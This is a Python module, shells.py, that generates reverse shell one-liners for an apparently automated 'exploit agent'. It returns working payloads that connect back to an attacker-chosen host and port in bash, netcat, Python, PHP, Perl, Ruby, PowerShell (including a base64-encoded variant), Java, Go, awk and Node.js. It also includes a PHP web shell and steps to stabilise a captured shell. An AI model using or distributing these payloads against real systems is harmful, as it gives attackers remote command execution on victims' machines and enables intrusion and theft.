"""
shells.py — reverse shell one-liner library.

The exploit agent imports this to quickly get the right
reverse shell for the target environment.
"""


def get_shell(lhost: str, lport: int, shell_type: str = "bash") -> str:
    """Return a reverse shell one-liner for the given type."""
    shells = {
        # ── Bash / sh ─────────────────────────────────────────────────────
        "bash": f"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1",
        "bash_196": f"0<&196;exec 196<>/dev/tcp/{lhost}/{lport}; sh <&196 >&196 2>&196",
        "sh": f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {lhost} {lport} >/tmp/f",
        "netcat": f"nc -e /bin/sh {lhost} {lport}",
        "nc_openbsd": f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {lhost} {lport} >/tmp/f",

        # ── Python ────────────────────────────────────────────────────────
        "python3": (
            f"python3 -c 'import socket,subprocess,os;"
            f"s=socket.socket();s.connect((\"{lhost}\",{lport}));"
            f"os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
            f"subprocess.call([\"/bin/sh\",\"-i\"])'"
        ),
        "python2": (
            f"python -c 'import socket,subprocess,os;"
            f"s=socket.socket();s.connect((\"{lhost}\",{lport}));"
            f"os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
            f"subprocess.call([\"/bin/sh\",\"-i\"])'"
        ),

        # ── PHP ───────────────────────────────────────────────────────────
        "php": (
            f"php -r '$sock=fsockopen(\"{lhost}\",{lport});"
            f"exec(\"/bin/sh -i <&3 >&3 2>&3\");'"
        ),
        "php_web": (
            f"<?php system($_GET['cmd']); ?>"
        ),
        "php_web_full": (
            f"<?php $sock=fsockopen(\"{lhost}\",{lport});"
            f"$proc=proc_open(\"/bin/sh -i\",array(0=>$sock,1=>$sock,2=>$sock),$pipes); ?>"
        ),

        # ── Perl ──────────────────────────────────────────────────────────
        "perl": (
            f"perl -e 'use Socket;$i=\"{lhost}\";$p={lport};"
            f"socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"
            f"connect(S,sockaddr_in($p,inet_aton($i)));"
            f"open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");"
            f"exec(\"/bin/sh -i\");'"
        ),

        # ── Ruby ──────────────────────────────────────────────────────────
        "ruby": (
            f"ruby -rsocket -e 'spawn(\"/bin/sh\","
            f"[:in,:out,:err]=>TCPSocket.new(\"{lhost}\",{lport}))'"
        ),

        # ── PowerShell ────────────────────────────────────────────────────
        "powershell": (
            f"powershell -nop -c \"$client=New-Object System.Net.Sockets.TCPClient('{lhost}',{lport});"
            f"$stream=$client.GetStream();"
            f"[byte[]]$bytes=0..65535|%{{0}};"
            f"while(($i=$stream.Read($bytes,0,$bytes.Length)) -ne 0){{"
            f"$data=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);"
            f"$sb=(iex $data 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';"
            f"$sb3=([text.encoding]::ASCII).GetBytes($sb2);"
            f"$stream.Write($sb3,0,$sb3.Length);$stream.Flush()}};$client.Close()\""
        ),
        "powershell_b64": _ps_b64(lhost, lport),

        # ── Java ──────────────────────────────────────────────────────────
        "java": (
            f"r = Runtime.getRuntime();"
            f"p = r.exec(new String[]{{\"bash\",\"-c\","
            f"\"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1\"}});"
            f"p.waitFor();"
        ),

        # ── Golang ────────────────────────────────────────────────────────
        "golang": (
            f"echo 'package main;import\"os/exec\";import\"net\";func main(){{"
            f"c,_:=net.Dial(\"tcp\",\"{lhost}:{lport}\");"
            f"cmd:=exec.Command(\"/bin/sh\");"
            f"cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}}' > /tmp/sh.go && go run /tmp/sh.go"
        ),

        # ── Awk ───────────────────────────────────────────────────────────
        "awk": (
            f"awk 'BEGIN {{s = \"/inet/tcp/0/{lhost}/{lport}\"; while(42) "
            f"{{ do {{ printf \"shell>\" |& s; s |& getline c; if(c){{ while ((c |& getline) > 0) "
            f"print |& s; close(c)}}}} while(c != \"exit\") }}}}'"
        ),

        # ── Node.js ───────────────────────────────────────────────────────
        "nodejs": (
            f"node -e \"(function(){{"
            f"var net=require('net'),"
            f"cp=require('child_process'),"
            f"sh=cp.spawn('/bin/sh',[]);"
            f"var client=new net.Socket();"
            f"client.connect({lport},'{lhost}',function(){{"
            f"client.pipe(sh.stdin);sh.stdout.pipe(client);sh.stderr.pipe(client);}});"
            f"return /a/;}})();\""
        ),
    }
    return shells.get(shell_type, shells["bash"])


def _ps_b64(lhost: str, lport: int) -> str:
    import base64
    cmd = (
        f"$client=New-Object System.Net.Sockets.TCPClient('{lhost}',{lport});"
        f"$stream=$client.GetStream();"
        f"[byte[]]$bytes=0..65535|%{{0}};"
        f"while(($i=$stream.Read($bytes,0,$bytes.Length)) -ne 0){{"
        f"$data=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);"
        f"$sb=(iex $data 2>&1|Out-String);"
        f"$sb2=$sb+'PS '+(pwd).Path+'> ';"
        f"$sb3=([text.encoding]::ASCII).GetBytes($sb2);"
        f"$stream.Write($sb3,0,$sb3.Length);"
        f"$stream.Flush()}};$client.Close()"
    )
    b64 = base64.b64encode(cmd.encode("utf-16-le")).decode()
    return f"powershell -EncodedCommand {b64}"


def stabilise_shell() -> list[str]:
    """Commands to run after catching a dumb shell to make it interactive."""
    return [
        "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'",
        # After this, press Ctrl+Z, then run in your terminal:
        # stty raw -echo; fg
        # Then in the shell:
        "export TERM=xterm",
        "stty rows 50 cols 200",
    ]


def all_types() -> list[str]:
    return [
        "bash", "bash_196", "sh", "netcat", "nc_openbsd",
        "python3", "python2",
        "php", "php_web", "php_web_full",
        "perl", "ruby",
        "powershell", "powershell_b64",
        "java", "golang", "awk", "nodejs",
    ]
